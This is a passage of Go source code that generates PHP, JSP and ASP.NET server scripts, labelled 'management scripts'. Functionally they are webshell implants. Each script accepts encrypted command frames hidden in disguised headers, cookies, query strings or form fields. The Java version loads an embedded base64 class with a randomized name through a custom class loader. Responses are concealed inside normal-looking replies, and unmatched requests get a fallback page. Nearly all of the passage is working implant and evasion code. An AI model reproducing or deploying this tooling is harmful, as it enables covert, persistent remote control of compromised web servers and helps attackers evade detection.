    $cookiePairs = $parsePairs(isset($_SERVER['HTTP_COOKIE']) ? (string) $_SERVER['HTTP_COOKIE'] : '', ';', false);
    $reqPath = isset($_SERVER['REQUEST_URI']) ? (string) parse_url((string) $_SERVER['REQUEST_URI'], PHP_URL_PATH) : '/';

    $gateOk = (strcasecmp($method, $cfg['req_method']) === 0);
    if ($gateOk && $cfg['req_ct'] !== '') {
        $semi = strpos($rawCT, ';');
        $media = strtolower(trim($semi === false ? $rawCT : substr($rawCT, 0, $semi)));
        if ($media !== $cfg['req_ct']) $gateOk = false;
    }
    if ($gateOk) {
        foreach ($cfg['req_match'] as $rule) {
            $loc = $rule[0]; $name = $rule[1]; $op = $rule[2]; $val = $rule[3];
            $matched = false;
            if ($loc === 'header') {
                foreach ($getHeaderVals($name) as $hv) {
                    if ($matchVal($hv, $op, $val)) { $matched = true; break; }
                }
            } elseif ($loc === 'query') {
                if (isset($queryPairs[$name])) {
                    foreach ($queryPairs[$name] as $qv) {
                        if ($matchVal($qv, $op, $val)) { $matched = true; break; }
                    }
                }
            } elseif ($loc === 'cookie') {
                if (isset($cookiePairs[$name])) {
                    foreach ($cookiePairs[$name] as $cv) {
                        if ($matchVal($cv, $op, $val)) { $matched = true; break; }
                    }
                }
            } elseif ($loc === 'content_type') {
                $matched = $matchVal($rawCT, $op, $val);
            } elseif ($loc === 'path') {
                $matched = $matchVal($reqPath, $op, $val);
            }
            if (!$matched) { $gateOk = false; break; }
        }
    }

    if ($gateOk) {
        $carrierRaw = null;
        $cType = $cfg['req_carrier'];
        $field = $cfg['req_field'];
        if ($cType === 'raw_body') {
            $carrierRaw = $readRawInput($cfg['max_req_bytes']);
        } elseif ($cType === 'template') {
            $raw = $readRawInput($cfg['max_req_bytes']);
            if (is_string($raw)) {
                $left = $cfg['req_left'];
                $right = $cfg['req_right'];
                $start = 0;
                $ok = true;
                if ($left !== '') {
                    $idx = strpos($raw, $left);
                    if ($idx === false) { $ok = false; } else { $start = $idx + strlen($left); }
                }
                if ($ok) {
                    if ($right === '') {
                        $carrierRaw = substr($raw, $start);
                    } else {
                        $end = strpos($raw, $right, $start);
                        if ($end !== false) $carrierRaw = substr($raw, $start, $end - $start);
                    }
                }
            }
        } elseif ($cType === 'form_field') {
            $raw = $readRawInput($cfg['max_req_bytes']);
            if (is_string($raw) && $raw !== '') {
                $formPairs = $parsePairs($raw, '&', true);
                if (isset($formPairs[$field][0])) $carrierRaw = $formPairs[$field][0];
            } elseif (isset($_POST[$field]) && is_string($_POST[$field])) {
                $carrierRaw = $_POST[$field];
            }
        } elseif ($cType === 'multipart_field') {
            $readUploadFile = function () use ($field, $cfg) {
                if (!isset($_FILES[$field]['tmp_name']) || !is_string($_FILES[$field]['tmp_name']) || $_FILES[$field]['tmp_name'] === '') {
                    return null;
                }
                if (isset($_FILES[$field]['error']) && (int) $_FILES[$field]['error'] !== UPLOAD_ERR_OK) {
                    return null;
                }
                if (isset($_FILES[$field]['size']) && (int) $_FILES[$field]['size'] > $cfg['max_req_bytes']) {
                    return null;
                }
                $v = @file_get_contents($_FILES[$field]['tmp_name']);
                if ($v !== false && strlen($v) <= $cfg['max_req_bytes']) {
                    return $v;
                }
                return null;
            };
            if ($cfg['req_prefer_file']) {
                $carrierRaw = $readUploadFile();
            }
            if ($carrierRaw === null && !$cfg['req_prefer_file'] && isset($_POST[$field]) && is_string($_POST[$field]) && strlen($_POST[$field]) <= $cfg['max_req_bytes']) {
                $carrierRaw = $_POST[$field];
            }
            if ($carrierRaw === null && !$cfg['req_prefer_file']) {
                $carrierRaw = $readUploadFile();
            }
            if ($carrierRaw === null) {
                $raw = $readRawInput($cfg['max_req_bytes']);
                if (is_string($raw)) $carrierRaw = $extractMultipart($raw, $rawCT, $field);
            }
        } elseif ($cType === 'header') {
            $hvs = $getHeaderVals($field);
            if (isset($hvs[0]) && strlen($hvs[0]) <= NN_MAX_NON_BODY) $carrierRaw = $hvs[0];
        } elseif ($cType === 'cookie') {
            if (isset($cookiePairs[$field][0]) && strlen($cookiePairs[$field][0]) <= NN_MAX_NON_BODY) $carrierRaw = $cookiePairs[$field][0];
        } elseif ($cType === 'query') {
            if (isset($queryPairs[$field][0]) && strlen($queryPairs[$field][0]) <= NN_MAX_NON_BODY) $carrierRaw = $queryPairs[$field][0];
        }

        $wire = $decodePayload($carrierRaw, $cfg['req_encoding']);
        if (is_string($wire) && strlen($wire) >= NN_MIN_FRAME_SIZE && strlen($wire) <= NN_MAX_WIRE_FRAME) {
            $psk = pack('H*', $pskHex);
            $out = null;
            $obLevel = ob_get_level();
            ob_start();
            try {
                $connector = new NoOneConnector($psk);
                $out = $connector->handleInboundFrame($wire, time());
            } catch (Throwable $e) {
                $out = null;
            } catch (Exception $e) {
                $out = null;
            }
            while (ob_get_level() > $obLevel) {
                ob_end_clean();
            }
            if (is_string($out)) {
                $encoded = $encodePayload($out, $cfg['resp_encoding']);
                if (!is_string($encoded)) {
                    header('HTTP/1.1 500 Internal Server Error', true, 500);
                    exit;
                }
                $rc = $cfg['resp_carrier'];
                if (($rc === 'header' || $rc === 'cookie') && strlen($encoded) > NN_MAX_NON_BODY) {
                    header('HTTP/1.1 500 Internal Server Error', true, 500);
                    exit;
                }
                if (function_exists('http_response_code')) {
                    http_response_code($cfg['resp_status']);
                } else {
                    header('HTTP/1.1 ' . $cfg['resp_status'], true, $cfg['resp_status']);
                }
                if (!$cfg['resp_has_cc']) header('Cache-Control: no-store');
                foreach ($cfg['resp_headers'] as $rh) {
                    header($rh[0] . ': ' . $rh[1]);
                }
                if ($cfg['resp_ct'] !== '') header('Content-Type: ' . $cfg['resp_ct']);
                $respBody = '';
                if ($rc === 'raw_body') {
                    $respBody = $encoded;
                } elseif ($rc === 'template') {
                    $respBody = $cfg['resp_prefix'] . $encoded . $cfg['resp_suffix'];
                } elseif ($rc === 'header') {
                    header($cfg['resp_field'] . ': ' . $encoded);
                } elseif ($rc === 'cookie') {
                    header('Set-Cookie: ' . $cfg['resp_field'] . '=' . $encoded . '; Path=/; HttpOnly', false);
                }
                header('Content-Length: ' . strlen($respBody));
                echo $respBody;
                exit;
            }
        }
    }
%s
});
`,
		headerComment,
		nnep.MaxWireFrameBytes,
		nnep.MaxNonBodyCarrierBytes,
		connSrc,
		quotePHPString(pskHex),
		quotePHPString(tp.Request.Method),
		quotePHPString(reqCT),
		rulesBuf.String(),
		quotePHPString(tp.Request.Carrier.Type),
		quotePHPString(tp.Request.Carrier.FieldName),
		preferFile,
		quotePHPString(tp.Request.Carrier.LeftAnchor),
		quotePHPString(tp.Request.Carrier.RightAnchor),
		quotePHPString(tp.Request.Encoding),
		maxReqBytes,
		tp.Response.StatusCode,
		quotePHPString(tp.Response.ContentType),
		respHeadersBuf.String(),
		boolLiteral(hasCacheControlHeader(tp.Response.Headers)),
		quotePHPString(tp.Response.Carrier.Type),
		quotePHPString(tp.Response.Carrier.FieldName),
		quotePHPString(respPrefix),
		quotePHPString(respSuffix),
		quotePHPString(tp.Response.Encoding),
		tailSnippet,
	)

	base := generatePHP(pskHex, phpBytes, prependMode)
	return &GeneratedScript{
		Runtime:       "php",
		Profile:       profileID,
		Filename:      filename,
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   base.DeployGuide,
		RollbackGuide: base.RollbackGuide,
		SHA256:        sha256HexString(content),
	}
}

func boolLiteral(b bool) string {
	if b {
		return "true"
	}
	return "false"
}

// ==================== Java (JSP / Jakarta Filter / Javax Filter) ====================

func formatJavaStringArray(items []string, scriptBlock bool) string {
	if len(items) == 0 {
		return "new String[0]"
	}
	var b strings.Builder
	b.WriteString("new String[]{")
	for i, s := range items {
		if i > 0 {
			b.WriteString(", ")
		}
		if scriptBlock {
			b.WriteString(quoteScriptBlockDoubleString(s))
		} else {
			b.WriteString(quoteDoubleString(s))
		}
	}
	b.WriteByte('}')
	return b.String()
}

func flattenMatchRules(rules []nnep.MatchRule) []string {
	out := make([]string, 0, len(rules)*4)
	for _, r := range rules {
		out = append(out,
			strings.ToLower(strings.TrimSpace(r.Location)),
			r.Name,
			strings.ToLower(strings.TrimSpace(r.Op)),
			r.Value,
		)
	}
	return out
}

func flattenHeaderPairs(headers map[string]string) []string {
	pairs := sortedHeaderPairs(headers)
	out := make([]string, 0, len(pairs)*2)
	for _, kv := range pairs {
		out = append(out, kv[0], kv[1])
	}
	return out
}

func javaTrafficHelperMethods() string {
	return `private static boolean nnMatchVal(String actual, String op, String expected) {
    if ("exists".equals(op)) return actual != null && actual.length() > 0;
    if (actual == null) return false;
    if ("exact".equals(op)) return actual.equals(expected);
    if ("prefix".equals(op)) return actual.startsWith(expected);
    if ("contains".equals(op)) return actual.contains(expected);
    return false;
}

private static Map<String, List<String>> nnParseCookies(String raw) {
    Map<String, List<String>> out = new HashMap<String, List<String>>();
    if (raw == null || raw.length() == 0) return out;
    String[] parts = raw.split(";");
    for (int i = 0; i < parts.length; i++) {
        String part = parts[i].trim();
        int eq = part.indexOf('=');
        if (eq > 0) {
            String k = part.substring(0, eq).trim();
            String v = part.substring(eq + 1).trim();
            if (k.length() > 0) {
                List<String> list = out.get(k);
                if (list == null) {
                    list = new ArrayList<String>();
                    out.put(k, list);
                }
                list.add(v);
            }
        }
    }
    return out;
}

private static Map<String, List<String>> nnParseQuery(String raw) {
    Map<String, List<String>> out = new HashMap<String, List<String>>();
    if (raw == null || raw.length() == 0) return out;
    String[] parts = raw.split("&");
    for (int i = 0; i < parts.length; i++) {
        String part = parts[i];
        if (part.length() == 0) continue;
        int eq = part.indexOf('=');
        String k = eq >= 0 ? part.substring(0, eq) : part;
        String v = eq >= 0 ? part.substring(eq + 1) : "";
        try {
            k = java.net.URLDecoder.decode(k, "UTF-8");
            v = java.net.URLDecoder.decode(v, "UTF-8");
        } catch (Exception ignored) {
            continue;
        }
        List<String> list = out.get(k);
        if (list == null) {
            list = new ArrayList<String>();
            out.put(k, list);
        }
        list.add(v);
    }
    return out;
}

private static int nnIndexOf(byte[] hay, byte[] needle, int from) {
    if (needle.length == 0) return from;
    int max = hay.length - needle.length;
    for (int i = from; i <= max; i++) {
        int j = 0;
        while (j < needle.length && hay[i + j] == needle[j]) j++;
        if (j == needle.length) return i;
    }
    return -1;
}

private static byte[] nnExtractAnchored(byte[] body, String left, String right) {
    if (body == null) return null;
    if (left.length() == 0 && right.length() == 0) return body;
    int start = 0;
    if (left.length() > 0) {
        byte[] lb = left.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        int idx = nnIndexOf(body, lb, 0);
        if (idx < 0) return null;
        start = idx + lb.length;
    }
    if (right.length() == 0) {
        return Arrays.copyOfRange(body, start, body.length);
    }
    byte[] rb = right.getBytes(java.nio.charset.StandardCharsets.UTF_8);
    int end = nnIndexOf(body, rb, start);
    if (end < 0) return null;
    return Arrays.copyOfRange(body, start, end);
}

private static boolean nnHasDispositionName(String hdr, String fieldName) {
    String lower = hdr.toLowerCase(Locale.ROOT);
    int cdIdx = lower.indexOf("content-disposition:");
    if (cdIdx < 0) return false;
    int lineEnd = hdr.indexOf('\r', cdIdx);
    String line = lineEnd >= 0 ? hdr.substring(cdIdx, lineEnd) : hdr.substring(cdIdx);
    String target = "name=\"" + fieldName + "\"";
    int from = 0;
    while (true) {
        int idx = line.indexOf(target, from);
        if (idx < 0) return false;
        if (idx == 0) return true;
        char prev = line.charAt(idx - 1);
        if (prev == ';' || prev == ' ' || prev == '\t') return true;
        from = idx + 1;
    }
}

private static byte[] nnExtractMultipart(byte[] body, String rawCT, String fieldName) {
    if (body == null || rawCT == null) return null;
    String lower = rawCT.toLowerCase(Locale.ROOT);
    int bIdx = lower.indexOf("boundary=");
    if (bIdx < 0) return null;
    String bPart = rawCT.substring(bIdx + 9).trim();
    String boundary;
    if (bPart.startsWith("\"")) {
        int endQ = bPart.indexOf('"', 1);
        if (endQ < 0) return null;
        boundary = bPart.substring(1, endQ);
    } else {
        int semi = bPart.indexOf(';');
        boundary = (semi >= 0 ? bPart.substring(0, semi) : bPart).trim();
    }
    if (boundary.length() == 0) return null;
    byte[] delim = ("--" + boundary).getBytes(java.nio.charset.StandardCharsets.UTF_8);
    byte[] sep = new byte[]{'\r', '\n', '\r', '\n'};
    int pos = nnIndexOf(body, delim, 0);
    while (pos >= 0) {
        int partStart = pos + delim.length;
        if (partStart + 1 < body.length && body[partStart] == '-' && body[partStart + 1] == '-') break;
        if (partStart + 1 < body.length && body[partStart] == '\r' && body[partStart + 1] == '\n') partStart += 2;
        int nextPos = nnIndexOf(body, delim, partStart);
        if (nextPos < 0) break;
        int partEnd = nextPos;
        if (partEnd >= 2 && body[partEnd - 2] == '\r' && body[partEnd - 1] == '\n') partEnd -= 2;
        int hdrEnd = nnIndexOf(body, sep, partStart);
        if (hdrEnd >= 0 && hdrEnd < partEnd) {
            String hdr = new String(body, partStart, hdrEnd - partStart, java.nio.charset.StandardCharsets.UTF_8);
            if (nnHasDispositionName(hdr, fieldName)) {
                return Arrays.copyOfRange(body, hdrEnd + 4, partEnd);
            }
        }
        pos = nextPos;
    }
    return null;
}

private static byte[] nnDecodeBytes(byte[] raw, String encoding) {
    if (raw == null) return null;
    if ("raw".equals(encoding)) return raw;
    String s = new String(raw, java.nio.charset.StandardCharsets.UTF_8).trim();
    if (s.length() == 0) return null;
    try {
        if ("base64url".equals(encoding)) {
            if (s.indexOf('+') >= 0 || s.indexOf('/') >= 0) return null;
            int end = s.length();
            while (end > 0 && s.charAt(end - 1) == '=') end--;
            return Base64.getUrlDecoder().decode(s.substring(0, end));
        }
        if ("base64".equals(encoding)) {
            return Base64.getDecoder().decode(s);
        }
        if ("hex".equals(encoding)) {
            if ((s.length() & 1) != 0) return null;
            byte[] out = new byte[s.length() / 2];
            for (int i = 0; i < out.length; i++) {
                int hi = Character.digit(s.charAt(i * 2), 16);
                int lo = Character.digit(s.charAt(i * 2 + 1), 16);
                if (hi < 0 || lo < 0) return null;
                out[i] = (byte) ((hi << 4) | lo);
            }
            return out;
        }
    } catch (IllegalArgumentException ignored) {
        return null;
    }
    return null;
}

private static byte[] nnEncodeBytes(byte[] raw, String encoding) {
    if (raw == null) return null;
    if ("raw".equals(encoding)) return raw;
    if ("base64url".equals(encoding)) return Base64.getUrlEncoder().withoutPadding().encode(raw);
    if ("base64".equals(encoding)) return Base64.getEncoder().encode(raw);
    if ("hex".equals(encoding)) {
        final char[] hex = "0123456789abcdef".toCharArray();
        byte[] out = new byte[raw.length * 2];
        for (int i = 0; i < raw.length; i++) {
            int v = raw[i] & 0xFF;
            out[i * 2] = (byte) hex[v >>> 4];
            out[i * 2 + 1] = (byte) hex[v & 0x0F];
        }
        return out;
    }
    return null;
}`
}

func generateJavaJSPWithTrafficProfile(pskHex, keyTag string, classBytes []byte, tp nnep.TrafficProfile) (*GeneratedScript, error) {
	renamedBytes, connectorClass, err := javaclass.RandomizeClassName(classBytes, "Connector")
	if err != nil {
		return nil, fmt.Errorf("randomize java connector class: %w", err)
	}
	b64Expr := wrapBase64String(renamedBytes, "        ", "+")
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)

	content := fmt.Sprintf(`<%%@ page trimDirectiveWhitespaces="true" import="java.io.*,java.util.*" %%><%%!
// NoOne Official Management Script for Java (Tomcat 9 javax.servlet & Tomcat 10 jakarta.servlet) with compiled TrafficProfile.
private static final String NN_PSK_HEX = %s;
private static final String NN_ATTR_KEY = "noone.connector.%s";
private static final String NN_CONNECTOR_CLASS = %s;
private static final int NN_MIN_FRAME_SIZE = 31;
private static final int NN_MAX_WIRE_FRAME = %d;
private static final int NN_MAX_NON_BODY = %d;
private static final int NN_MAX_REQ_BYTES = %d;
private static final String NN_REQ_METHOD = %s;
private static final String NN_REQ_CT = %s;
private static final String[] NN_REQ_MATCH = %s;
private static final String NN_REQ_CARRIER = %s;
private static final String NN_REQ_FIELD = %s;
private static final String NN_REQ_LEFT = %s;
private static final String NN_REQ_RIGHT = %s;
private static final String NN_REQ_ENC = %s;
private static final int NN_RESP_STATUS = %d;
private static final String NN_RESP_CT = %s;
private static final String[] NN_RESP_HEADERS = %s;
private static final boolean NN_RESP_HAS_CC = %t;
private static final String NN_RESP_CARRIER = %s;
private static final String NN_RESP_FIELD = %s;
private static final String NN_RESP_PREFIX = %s;
private static final String NN_RESP_SUFFIX = %s;
private static final String NN_RESP_ENC = %s;
private static final int NN_FB_STATUS = %d;
private static final String NN_FB_CT = %s;
private static final String NN_FB_BODY = %s;
private static final Object NN_LOCK = new Object();
private static final Object NN_LOAD_FAILED = new Object();

private static final String NN_CONNECTOR_B64 =
%s;

private static byte[] nnHexToBytes(String hex) {
    if (hex == null || hex.length() != 64) return null;
    byte[] out = new byte[32];
    for (int i = 0; i < 32; i++) {
        int hi = Character.digit(hex.charAt(i * 2), 16);
        int lo = Character.digit(hex.charAt(i * 2 + 1), 16);
        if (hi < 0 || lo < 0) return null;
        out[i] = (byte) ((hi << 4) | lo);
    }
    return out;
}

private static Object nnLoadConnector(final byte[] classBytes, byte[] psk) throws Exception {
    ClassLoader loader = new ClassLoader(Thread.currentThread().getContextClassLoader()) {
        @Override
        protected Class<?> findClass(String name) throws ClassNotFoundException {
            if (NN_CONNECTOR_CLASS.equals(name)) {
                return defineClass(name, classBytes, 0, classBytes.length);
            }
            throw new ClassNotFoundException(name);
        }
    };
    Class<?> cls = loader.loadClass(NN_CONNECTOR_CLASS);
    return cls.getConstructor(byte[].class).newInstance(psk);
}

private static byte[] nnInvoke(Object connector, byte[] wire, int nowSec) {
    byte[][] holder = new byte[1][];
    boolean handled = connector.equals(new Object[]{wire, holder, Integer.valueOf(nowSec)});
    return handled ? holder[0] : null;
}

%s
%%><%%
byte[] nnBinaryOut = null;
String nnRawCT = request.getContentType();
Map<String, List<String>> nnCookies = nnParseCookies(request.getHeader("Cookie"));
Map<String, List<String>> nnQuery = nnParseQuery(request.getQueryString());
boolean nnGateOk = NN_REQ_METHOD.equalsIgnoreCase(request.getMethod());
if (nnGateOk && NN_REQ_CT.length() > 0) {
    String nnMedia = nnRawCT == null ? "" : nnRawCT;
    int nnSemi = nnMedia.indexOf(';');
    if (nnSemi >= 0) nnMedia = nnMedia.substring(0, nnSemi);
    nnGateOk = NN_REQ_CT.equalsIgnoreCase(nnMedia.trim());
}
if (nnGateOk) {
    for (int i = 0; i + 3 < NN_REQ_MATCH.length; i += 4) {
        String loc = NN_REQ_MATCH[i];
        String name = NN_REQ_MATCH[i + 1];
        String op = NN_REQ_MATCH[i + 2];
        String val = NN_REQ_MATCH[i + 3];
        boolean matched = false;
        if ("header".equals(loc)) {
            Enumeration<String> vals = request.getHeaders(name);
            while (vals != null && vals.hasMoreElements()) {
                if (nnMatchVal(vals.nextElement(), op, val)) { matched = true; break; }
            }
        } else if ("query".equals(loc)) {
            List<String> qvs = nnQuery.get(name);
            if (qvs != null) {
                for (int j = 0; j < qvs.size(); j++) {
                    if (nnMatchVal(qvs.get(j), op, val)) { matched = true; break; }
                }
            }
        } else if ("cookie".equals(loc)) {
            List<String> cvs = nnCookies.get(name);
            if (cvs != null) {
                for (int j = 0; j < cvs.size(); j++) {
                    if (nnMatchVal(cvs.get(j), op, val)) { matched = true; break; }
                }
            }
        } else if ("content_type".equals(loc)) {
            matched = nnMatchVal(nnRawCT, op, val);
        } else if ("path".equals(loc)) {
            matched = nnMatchVal(request.getRequestURI(), op, val);
        }
        if (!matched) { nnGateOk = false; break; }
    }
}
if (nnGateOk) {
    byte[] nnCarrier = null;
    boolean nnIsBody = "raw_body".equals(NN_REQ_CARRIER) || "template".equals(NN_REQ_CARRIER)
            || "form_field".equals(NN_REQ_CARRIER) || "multipart_field".equals(NN_REQ_CARRIER);
    if (nnIsBody) {
        long declaredLen = request.getContentLengthLong();
        if (declaredLen < 0L || declaredLen <= NN_MAX_REQ_BYTES) {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            InputStream in = request.getInputStream();
            byte[] buf = new byte[8192];
            long total = 0L;
            int n;
            while ((n = in.read(buf)) != -1) {
                total += n;
                if (total > NN_MAX_REQ_BYTES) { bos = null; break; }
                bos.write(buf, 0, n);
            }
            if (bos != null) {
                byte[] rawBody = bos.toByteArray();
                if ("raw_body".equals(NN_REQ_CARRIER)) {
                    nnCarrier = rawBody;
                } else if ("template".equals(NN_REQ_CARRIER)) {
                    nnCarrier = nnExtractAnchored(rawBody, NN_REQ_LEFT, NN_REQ_RIGHT);
                } else if ("form_field".equals(NN_REQ_CARRIER)) {
                    Map<String, List<String>> fm = nnParseQuery(new String(rawBody, java.nio.charset.StandardCharsets.UTF_8));
                    List<String> fv = fm.get(NN_REQ_FIELD);
                    if (fv != null && fv.size() > 0) nnCarrier = fv.get(0).getBytes(java.nio.charset.StandardCharsets.UTF_8);
                } else if ("multipart_field".equals(NN_REQ_CARRIER)) {
                    nnCarrier = nnExtractMultipart(rawBody, nnRawCT, NN_REQ_FIELD);
                }
            }
        }
    } else if ("header".equals(NN_REQ_CARRIER)) {
        String hv = request.getHeader(NN_REQ_FIELD);
        if (hv != null && hv.length() <= NN_MAX_NON_BODY) nnCarrier = hv.getBytes(java.nio.charset.StandardCharsets.UTF_8);
    } else if ("cookie".equals(NN_REQ_CARRIER)) {
        List<String> cvs = nnCookies.get(NN_REQ_FIELD);
        if (cvs != null && cvs.size() > 0 && cvs.get(0).length() <= NN_MAX_NON_BODY) nnCarrier = cvs.get(0).getBytes(java.nio.charset.StandardCharsets.UTF_8);
    } else if ("query".equals(NN_REQ_CARRIER)) {
        List<String> qv = nnQuery.get(NN_REQ_FIELD);
        if (qv != null && qv.size() > 0 && qv.get(0).length() <= NN_MAX_NON_BODY) nnCarrier = qv.get(0).getBytes(java.nio.charset.StandardCharsets.UTF_8);
    }
    byte[] nnWire = nnDecodeBytes(nnCarrier, NN_REQ_ENC);
    if (nnWire != null && nnWire.length >= NN_MIN_FRAME_SIZE && nnWire.length <= NN_MAX_WIRE_FRAME) {
        Object active = application.getAttribute(NN_ATTR_KEY);
        if (active == null) {
            synchronized (NN_LOCK) {
                active = application.getAttribute(NN_ATTR_KEY);
                if (active == null) {
                    try {
                        byte[] psk = nnHexToBytes(NN_PSK_HEX);
                        if (psk != null) {
                            active = nnLoadConnector(Base64.getDecoder().decode(NN_CONNECTOR_B64), psk);
                        } else {
                            active = NN_LOAD_FAILED;
                        }
                    } catch (Throwable t) {
                        application.log("noone: connector load failed", t);
                        active = NN_LOAD_FAILED;
                    }
                    application.setAttribute(NN_ATTR_KEY, active);
                }
            }
        }
        if (active != null && active != NN_LOAD_FAILED) {
            try {
                int nowSec = (int) (System.currentTimeMillis() / 1000L);
                nnBinaryOut = nnInvoke(active, nnWire, nowSec);
            } catch (Throwable ignored) {
                nnBinaryOut = null;
            }
        }
    }
}
if (nnBinaryOut != null) {
    byte[] nnEnc = nnEncodeBytes(nnBinaryOut, NN_RESP_ENC);
    out.clearBuffer();
    response.resetBuffer();
    if (nnEnc == null || (("header".equals(NN_RESP_CARRIER) || "cookie".equals(NN_RESP_CARRIER)) && nnEnc.length > NN_MAX_NON_BODY)) {
        response.setStatus(500);
        return;
    }
    response.setStatus(NN_RESP_STATUS);
    if (!NN_RESP_HAS_CC) response.setHeader("Cache-Control", "no-store");
    for (int i = 0; i + 1 < NN_RESP_HEADERS.length; i += 2) {
        response.setHeader(NN_RESP_HEADERS[i], NN_RESP_HEADERS[i + 1]);
    }
    if (NN_RESP_CT.length() > 0) response.setContentType(NN_RESP_CT);
    byte[] nnBody = new byte[0];
    if ("raw_body".equals(NN_RESP_CARRIER)) {
        nnBody = nnEnc;
    } else if ("template".equals(NN_RESP_CARRIER)) {
        byte[] pre = NN_RESP_PREFIX.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        byte[] suf = NN_RESP_SUFFIX.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        nnBody = new byte[pre.length + nnEnc.length + suf.length];
        System.arraycopy(pre, 0, nnBody, 0, pre.length);
        System.arraycopy(nnEnc, 0, nnBody, pre.length, nnEnc.length);
        System.arraycopy(suf, 0, nnBody, pre.length + nnEnc.length, suf.length);
    } else if ("header".equals(NN_RESP_CARRIER)) {
        response.setHeader(NN_RESP_FIELD, new String(nnEnc, java.nio.charset.StandardCharsets.UTF_8));
    } else if ("cookie".equals(NN_RESP_CARRIER)) {
        response.addHeader("Set-Cookie", NN_RESP_FIELD + "=" + new String(nnEnc, java.nio.charset.StandardCharsets.UTF_8) + "; Path=/; HttpOnly");
    }
    response.setContentLength(nnBody.length);
    OutputStream os = response.getOutputStream();
    if (nnBody.length > 0) os.write(nnBody);
    os.flush();
    return;
}
out.clearBuffer();
response.setStatus(NN_FB_STATUS);
if (NN_FB_CT.length() > 0) response.setContentType(NN_FB_CT);
out.print(NN_FB_BODY);
%%>
`,
		quoteScriptBlockDoubleString(pskHex),
		keyTag,
		quoteScriptBlockDoubleString(connectorClass),
		nnep.MaxWireFrameBytes,
		nnep.MaxNonBodyCarrierBytes,
		tp.MaxEncodedRequestBytes(),
		quoteScriptBlockDoubleString(tp.Request.Method),
		quoteScriptBlockDoubleString(reqCT),
		formatJavaStringArray(flattenMatchRules(tp.Request.Match), true),
		quoteScriptBlockDoubleString(tp.Request.Carrier.Type),
		quoteScriptBlockDoubleString(tp.Request.Carrier.FieldName),
		quoteScriptBlockDoubleString(tp.Request.Carrier.LeftAnchor),
		quoteScriptBlockDoubleString(tp.Request.Carrier.RightAnchor),
		quoteScriptBlockDoubleString(tp.Request.Encoding),
		tp.Response.StatusCode,
		quoteScriptBlockDoubleString(tp.Response.ContentType),
		formatJavaStringArray(flattenHeaderPairs(tp.Response.Headers), true),
		hasCacheControlHeader(tp.Response.Headers),
		quoteScriptBlockDoubleString(tp.Response.Carrier.Type),
		quoteScriptBlockDoubleString(tp.Response.Carrier.FieldName),
		quoteScriptBlockDoubleString(respPrefix),
		quoteScriptBlockDoubleString(respSuffix),
		quoteScriptBlockDoubleString(tp.Response.Encoding),
		tp.Response.FallbackStatus,
		quoteScriptBlockDoubleString(tp.Response.FallbackContentType),
		quoteScriptBlockDoubleString(tp.Response.FallbackBody),
		b64Expr,
		javaTrafficHelperMethods(),
	)

	deployGuide, rollbackGuide := javaJSPGuides()
	return &GeneratedScript{
		Runtime:       "java",
		Profile:       "jsp",
		Filename:      "noone.jsp",
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   deployGuide,
		RollbackGuide: rollbackGuide,
		SHA256:        sha256HexString(content),
	}, nil
}

// ==================== .NET (ASP.NET Core 8+ & IIS .ashx) ====================

func formatCSharpStringArray(items []string, scriptBlock bool) string {
	if len(items) == 0 {
		return "new string[0]"
	}
	var b strings.Builder
	b.WriteString("new string[] { ")
	for i, s := range items {
		if i > 0 {
			b.WriteString(", ")
		}
		if scriptBlock {
			b.WriteString(quoteScriptBlockDoubleString(s))
		} else {
			b.WriteString(quoteDoubleString(s))
		}
	}
	b.WriteString(" }")
	return b.String()
}

func csharpTrafficHelpers() string {
	return `        private static bool MatchVal(string actual, string op, string expected)
        {
            if (op == "exists") return !string.IsNullOrEmpty(actual);
            if (actual == null) return false;
            if (op == "exact") return actual == expected;
            if (op == "prefix") return actual.StartsWith(expected, StringComparison.Ordinal);
            if (op == "contains") return actual.IndexOf(expected, StringComparison.Ordinal) >= 0;
            return false;
        }

        private static Dictionary<string, List<string>> ParseCookies(string raw)
        {
            var map = new Dictionary<string, List<string>>(StringComparer.Ordinal);
            if (string.IsNullOrEmpty(raw)) return map;
            string[] parts = raw.Split(';');
            for (int i = 0; i < parts.Length; i++)
            {
                string part = parts[i].Trim();
                int eq = part.IndexOf('=');
                if (eq > 0)
                {
                    string k = part.Substring(0, eq).Trim();
                    string v = part.Substring(eq + 1).Trim();
                    if (k.Length > 0)
                    {
                        List<string> list;
                        if (!map.TryGetValue(k, out list))
                        {
                            list = new List<string>();
                            map[k] = list;
                        }
                        list.Add(v);
                    }
                }
            }
            return map;
        }

        private static Dictionary<string, List<string>> ParseQuery(string raw)
        {
            var map = new Dictionary<string, List<string>>(StringComparer.Ordinal);
            if (string.IsNullOrEmpty(raw)) return map;
            if (raw.StartsWith("?", StringComparison.Ordinal)) raw = raw.Substring(1);
            string[] parts = raw.Split('&');
            for (int i = 0; i < parts.Length; i++)
            {
                string part = parts[i];
                if (part.Length == 0) continue;
                int eq = part.IndexOf('=');
                string rk = eq >= 0 ? part.Substring(0, eq) : part;
                string rv = eq >= 0 ? part.Substring(eq + 1) : "";
                string k;
                string v;
                try
                {
                    k = Uri.UnescapeDataString(rk.Replace('+', ' '));
                    v = Uri.UnescapeDataString(rv.Replace('+', ' '));
                }
                catch (UriFormatException)
                {
                    continue;
                }
                List<string> list;
                if (!map.TryGetValue(k, out list))
                {
                    list = new List<string>();
                    map[k] = list;
                }
                list.Add(v);
            }
            return map;
        }

        private static int IndexOfBytes(byte[] hay, byte[] needle, int from)
        {
            if (needle.Length == 0) return from;
            int max = hay.Length - needle.Length;
            for (int i = from; i <= max; i++)
            {
                int j = 0;
                while (j < needle.Length && hay[i + j] == needle[j]) j++;
                if (j == needle.Length) return i;
            }
            return -1;
        }

        private static byte[] ExtractAnchored(byte[] body, string left, string right)
        {
            if (body == null) return null;
            if (left.Length == 0 && right.Length == 0) return body;
            int start = 0;
            if (left.Length > 0)
            {
                byte[] lb = Encoding.UTF8.GetBytes(left);
                int idx = IndexOfBytes(body, lb, 0);
                if (idx < 0) return null;
                start = idx + lb.Length;
            }
            int end = body.Length;
            if (right.Length > 0)
            {
                byte[] rb = Encoding.UTF8.GetBytes(right);
                int rIdx = IndexOfBytes(body, rb, start);
                if (rIdx < 0) return null;
                end = rIdx;
            }
